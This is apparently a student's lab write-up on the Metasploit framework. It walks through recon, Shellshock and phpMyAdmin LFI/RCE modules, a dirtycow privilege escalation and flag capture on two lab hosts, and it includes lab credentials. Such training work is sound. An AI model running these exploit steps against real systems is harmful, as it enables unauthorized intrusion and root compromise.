# Overview
"It's important to understand some of the technical underpinnings associated with system exploitation before employing automated tools to do the work for us. Relying on a tool without understanding what is going on and the ramifications of the tool's use is a recipe for disaster. The term "script-kiddie" Links to an external site. describes this undesirable behavior.
Metasploit is a sophisticated tool. It can greatly enhance the efficiency of a pen test. It can also be extended to deal with new exploits as they are discovered. Before launching an exploit, it is advisable to look at the metasploit exploit ruby module description and code. In many cases, they credit the work of someone who took the time to find the exploit by hand."

# Goal
To get familiar with the Metasploit framework.

***
# Revisiting Cupcake - Metasploit tutorial
## Recon
1. Ping Target -> `ping 10.0.5.23`
2. Run quick NMAP scan to discover open ports -> `nmap -sS -vvv 10.0.5.23`
3. Run nmap to get more detail on discovered ports -> `nmap -sC -sV 10.0.5.23 -p 80,22`
4. Manually investigate port 80 -> `curl http://10.0.5.23` and `curl http://10.0.5.23/cgi-bin/status`

## Finding Exploits
1. Google/searchsploit/exploitdb services and versions to find potential vulnerabilities
2. Search under metasploit-framework/modules/-> `find /usr/share/metasploit-framework/modules/ "cgi" | grep "apache" | grep "cgi"

## Starting Metasploit
1. `msfconsole`
2. Use exploit of choice -> `use exploit/multi/http/apache_mod_cgi_bash_env_exec`
3. Use `options` to see options
4. To change the options (in this example):
    * `set RHOSTS 10.0.5.23`
    * `set TARGETURI /cgi-bin/status`
    * `set LPORT 443`
5. `exploit`
* `sessions -I` will list all the sessions we have
* `getuid` will obtain username
* drop a shell by using the command `shell`
* for a more interactive shell -> `python -c 'import pty; pty.spawn("/bin/bash")'`

## Privilege Escalation
1. `cat /etc/passwd` will show you samwise
2. `uname -a` shows you the OS version
3. We can find the exploit again -> `find /usr/share/exploitdb/exploits/ 40839 | grep "40839"`
4. Move it from your directory to a tmp directory -> from meterpreter: `upload /home/champuser/TechJournal-SEC335/week11/metasploit-framework/40839.c /tmp/dirty.c`
5. `shell` -> `cd /tmp`
6. Compile, give execute permissions and run -> `gcc dirty.c -o exploit -lcrypt -lpthread`
7. `chmod +x exploit`
8. `./exploit`

***

# Nacurinir Metasploit
## Recon
1. Ping Target -> `ping 10.0.5.28`<br>
<img width="726" height="183" alt="Screenshot 2026-04-26 at 5 44 13 AM" src="https://github.com/user-attachments/assets/6b3b3456-9f59-4843-9cc3-701c5c73686f" /><br>

2. Run quick NMAP scan to discover open ports -> `nmap -sS -vvv 10.0.5.28`<br>
<img width="742" height="401" alt="Screenshot 2026-04-26 at 5 45 29 AM" src="https://github.com/user-attachments/assets/0b48b857-80c2-4df6-ac6a-b0f4af9d415b" /><br>

3. Run nmap to get more detail on discovered ports -> `nmap -sC -sV 10.0.5.28 -p 80`<br>
<img width="730" height="271" alt="Screenshot 2026-04-26 at 5 46 32 AM" src="https://github.com/user-attachments/assets/b13c4fe5-c4dd-496e-b196-49e8d3636ab7" /><br>

4. Manually investigate port 80 -> `curl http://10.0.5.23`<br>
<img width="737" height="261" alt="Screenshot 2026-04-26 at 5 47 20 AM" src="https://github.com/user-attachments/assets/6708736e-45ab-4f29-b822-efdf43b2c65c" /><br>

## Finding Exploits
1. Dirb -> research phpmyadmin
2. `find /usr/share/metasploit-framework/modules | grep "phpmyadmin"`<br>
<img width="732" height="183" alt="Screenshot 2026-04-26 at 5 50 25 AM" src="https://github.com/user-attachments/assets/5b1dc2dd-c6c2-46f0-b419-0c3c355d3655" /><br>

## Starting Metasploit
1. `msfconsole`
2. Use exploit of choice -> `use exploit/multi/http/phpmyadmin_lfi_rce.rb`
3. Use `options` to see options<br>
<img width="757" height="657" alt="Screenshot 2026-04-26 at 5 54 30 AM" src="https://github.com/user-attachments/assets/83896396-61d4-4e48-9487-222ab6828115" /><br>

4. To change the options:
    * `set RHOSTS 10.0.5.28`
    * `set LPORT 443`
    * `set USERNAME gandalf`
    * `set PASSWORD shallnotpass`<br>
<img width="743" height="174" alt="Screenshot 2026-04-26 at 5 56 33 AM" src="https://github.com/user-attachments/assets/d8afefb5-c814-46d4-b5eb-32cd70343ffb" /><br>

5. `exploit`
* `sessions -I` will list all the sessions we have
* `getuid` will obtain username
* drop a shell by using the command `shell`
* for a more interactive shell -> `python -c 'import pty; pty.spawn("/bin/bash")'`<br>
<img width="723" height="92" alt="Screenshot 2026-04-26 at 5 58 53 AM" src="https://github.com/user-attachments/assets/88043ea2-3061-438d-a2cb-ef58fa26c04e" /><br>


## Privilege Escalation
1. `su gandalf`
2. `cd ~` -> `cat user-flag.txt`<br>
<img width="685" height="159" alt="Screenshot 2026-04-26 at 6 00 49 AM" src="https://github.com/user-attachments/assets/8e4bbc88-0cb7-4903-a04f-6199dd96e660" /><br>

3. `sudo su` -> `cd ~` -> `cat root-flag.txt`<br>
<img width="744" height="238" alt="Screenshot 2026-04-26 at 6 02 26 AM" src="https://github.com/user-attachments/assets/2e8c0033-533d-417d-a9a0-51e053648663" /><br>

***

# Reflection
I didn't have any trouble with this lab. I have to say that this process is way easier and less time consuming but I feel that makes it less satisfying. Also like you mentioned in the lab it can also lead to people just using things without understanding how they work.

